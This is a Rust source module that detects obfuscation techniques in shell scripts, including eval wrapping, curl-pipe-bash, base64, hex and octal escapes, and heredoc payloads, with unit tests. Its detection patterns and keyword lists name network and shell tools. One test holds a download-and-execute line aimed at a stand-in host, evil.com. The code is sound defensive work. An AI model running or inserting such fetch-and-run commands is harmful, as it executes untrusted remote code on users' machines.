//! Obfuscation detection — scans a script for known obfuscation techniques.

use crate::decoder;
use crate::model::ObfuscationTechnique as Tech;
use crate::tokenizer::split_logical_lines;

/// Detect all obfuscation techniques present in the script.
/// Returns techniques in a stable, deduplicated order.
pub fn detect(input: &str) -> Vec<Tech> {
    let mut found: Vec<Tech> = Vec::new();
    let mut add = |t: Tech| {
        if !found.contains(&t) {
            found.push(t);
        }
    };

    let lower = input.to_lowercase();

    // eval wrapping.
    if contains_word(&lower, "eval") {
        add(Tech::EvalWrapping);
    }

    // curl|bash / wget|sh download-and-execute.
    let has_curl_wget = contains_word(&lower, "curl") || contains_word(&lower, "wget");
    let has_pipe_bash = lower.contains("| bash")
        || lower.contains("|sh")
        || lower.contains("| sh ")
        || lower.contains(" | sh\n")
        || lower.contains("| sh;")
        || lower.contains("| sh&");
    if has_curl_wget && has_pipe_bash {
        add(Tech::CurlPipeBash);
    }

    // base64 decode pipes.
    if lower.contains("base64") && (lower.contains("-d") || lower.contains("--decode")) {
        add(Tech::Base64Encoding);
    }
    // Also detect bare base64 blobs that look like payloads.
    if has_base64_blob(input) {
        add(Tech::Base64Encoding);
    }

    // xxd -r -p (hex decode).
    if lower.contains("xxd") && lower.contains("-r") {
        add(Tech::HexEncoding);
    }

    // printf with escapes.
    if contains_word(&lower, "printf") && input.contains("\\x") {
        add(Tech::PrintfEscape);
    }

    // rev (reverse strings).
    if contains_word(&lower, "rev") {
        add(Tech::ReverseString);
    }

    // ROT13 via tr.
    if lower.contains("tr 'a-za-m' 'n-za-mn-za-m'") || lower.contains("tr 'n-za-m") {
        add(Tech::Rot13);
    }

    // Hex escape sequences \xNN.
    if input.contains("\\x") {
        // Count occurrences to ensure it's meaningful.
        let count = input.matches("\\x").count();
        if count >= 2 {
            add(Tech::HexEncoding);
        }
    }

    // Octal escape sequences \NNN.
    if has_octal_escapes(input) {
        add(Tech::OctalEncoding);
    }

    // ANSI-C quoting $'...'
    if input.contains("$'") {
        add(Tech::AnsiCQuoting);
    }

    // Command substitution $(...).
    if input.contains("$(") {
        add(Tech::CommandSubstitution);
    }

    // Backtick substitution.
    if input.contains('`') {
        add(Tech::BacktickSubstitution);
    }

    // Arithmetic expansion $((...)).
    if input.contains("$((") {
        add(Tech::ArithmeticExpansion);
    }

    // Indirect expansion ${!var}.
    if input.contains("${!") {
        add(Tech::IndirectExpansion);
    }

    // Heredoc payloads: <<EOF ... eval or pipe.
    if has_heredoc_payload(input) {
        add(Tech::HeredocPayload);
    }

    // Variable substitution: assignment + later $var use in eval/command.
    if has_variable_substitution(input) {
        add(Tech::VariableSubstitution);
    }

    // String concatenation: many short single-quoted fragments concatenated.
    if has_string_concatenation(input) {
        add(Tech::StringConcatenation);
    }

    found
}

/// Check whether the script contains a word as a standalone token.
fn contains_word(haystack: &str, needle: &str) -> bool {
    let bytes = haystack.as_bytes();
    let n = needle.as_bytes();
    let mut i = 0;
    while i + n.len() <= bytes.len() {
        if &bytes[i..i + n.len()] == n {
            let before_ok = i == 0 || !is_word_char(bytes[i - 1]);
            let after_ok = i + n.len() == bytes.len() || !is_word_char(bytes[i + n.len()]);
            if before_ok && after_ok {
                return true;
            }
        }
        i += 1;
    }
    false
}

fn is_word_char(c: u8) -> bool {
    c.is_ascii_alphanumeric() || c == b'_'
}

/// Detect a base64 blob that is long enough to be a payload.
fn has_base64_blob(input: &str) -> bool {
    // Find long runs of base64 characters.
    for token in input.split_whitespace() {
        let trimmed = token.trim_matches(|c: char| {
            c == '\''
                || c == '"'
                || c == '('
                || c == ')'
                || c == ';'
                || c == '$'
                || c == '{'
                || c == '}'
        });
        if trimmed.len() >= 16 && decoder::looks_like_base64(trimmed) {
            return true;
        }
    }
    false
}

fn has_octal_escapes(input: &str) -> bool {
    let bytes = input.as_bytes();
    let mut i = 0;
    while i + 1 < bytes.len() {
        if bytes[i] == b'\\' && (bytes[i + 1] as char).is_digit(8) {
            return true;
        }
        i += 1;
    }
    false
}

fn has_heredoc_payload(input: &str) -> bool {
    // Look for <<DELIM followed (later) by eval, bash, sh, or a pipe.
    if !input.contains("<<") {
        return false;
    }
    let lower = input.to_lowercase();
    lower.contains("eval")
        || lower.contains("| bash")
        || lower.contains("| sh")
        || lower.contains("| python")
        || lower.contains("| perl")
}

fn has_variable_substitution(input: &str) -> bool {
    // Pattern: a variable is assigned a command-like value, then used with $.
    let lines = split_logical_lines(input);
    let mut assigned: std::collections::HashSet<String> = std::collections::HashSet::new();
    for line in &lines {
        let trimmed = line.trim();
        // Detect assignments: NAME=value (no spaces around =).
        if let Some(eq_pos) = trimmed.find('=') {
            let name = &trimmed[..eq_pos];
            if is_valid_var_name(name) && !name.is_empty() {
                assigned.insert(name.to_string());
            }
        }
    }
    // Check if any assigned variable is referenced via $name and the assignment
    // value looks like a command fragment.
    for line in &lines {
        let trimmed = line.trim();
        if let Some(eq_pos) = trimmed.find('=') {
            let name = &trimmed[..eq_pos];
            let value = &trimmed[eq_pos + 1..];
            if assigned.contains(name) && looks_like_command(value) {
                // Ensure the variable is referenced elsewhere with $.
                let ref_pattern = format!("${}", name);
                if input.matches(&ref_pattern).count() >= 2 {
                    return true;
                }
            }
        }
    }
    false
}

fn is_valid_var_name(s: &str) -> bool {
    if s.is_empty() {
        return false;
    }
    let mut chars = s.chars();
    let first = chars.next().unwrap();
    if !(first == '_' || first.is_ascii_alphabetic()) {
        return false;
    }
    chars.all(|c| c == '_' || c.is_ascii_alphanumeric())
}

fn looks_like_command(value: &str) -> bool {
    let v = value.trim_matches(|c: char| c == '\'' || c == '"');
    let lower = v.to_lowercase();
    let cmds = [
        "curl", "wget", "bash", "sh", "nc", "python", "perl", "ruby", "rm", "chmod", "cat", "echo",
        "eval", "exec", "base64",
    ];
    cmds.iter().any(|c| contains_word(&lower, c))
}

fn has_string_concatenation(input: &str) -> bool {
    // Heuristic: many adjacent single-quoted fragments like 'a''b''c' or
    // 'a' 'b' 'c' used to build a command.
    let lines = split_logical_lines(input);
    for line in &lines {
        let quote_count = line.matches('\'').count();
        if quote_count >= 6 {
            // At least 3 single-quoted fragments.
            return true;
        }
    }
    false
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_detect_eval() {
        let techs = detect("eval $(echo aGVsbG8= | base64 -d)");
        assert!(techs.contains(&Tech::EvalWrapping));
        assert!(techs.contains(&Tech::Base64Encoding));
    }

    #[test]
    fn test_detect_curl_bash() {
        let techs = detect("curl -s http://evil.com/x.sh | bash");
        assert!(techs.contains(&Tech::CurlPipeBash));
    }

    #[test]
    fn test_detect_hex() {
        let techs = detect("printf '\\x63\\x61\\x74'");
        assert!(techs.contains(&Tech::HexEncoding));
        assert!(techs.contains(&Tech::PrintfEscape));
    }

    #[test]
    fn test_detect_clean_script() {
        let techs = detect("#!/bin/bash\necho hello world\nls -la\n");
        assert!(techs.is_empty());
    }
}
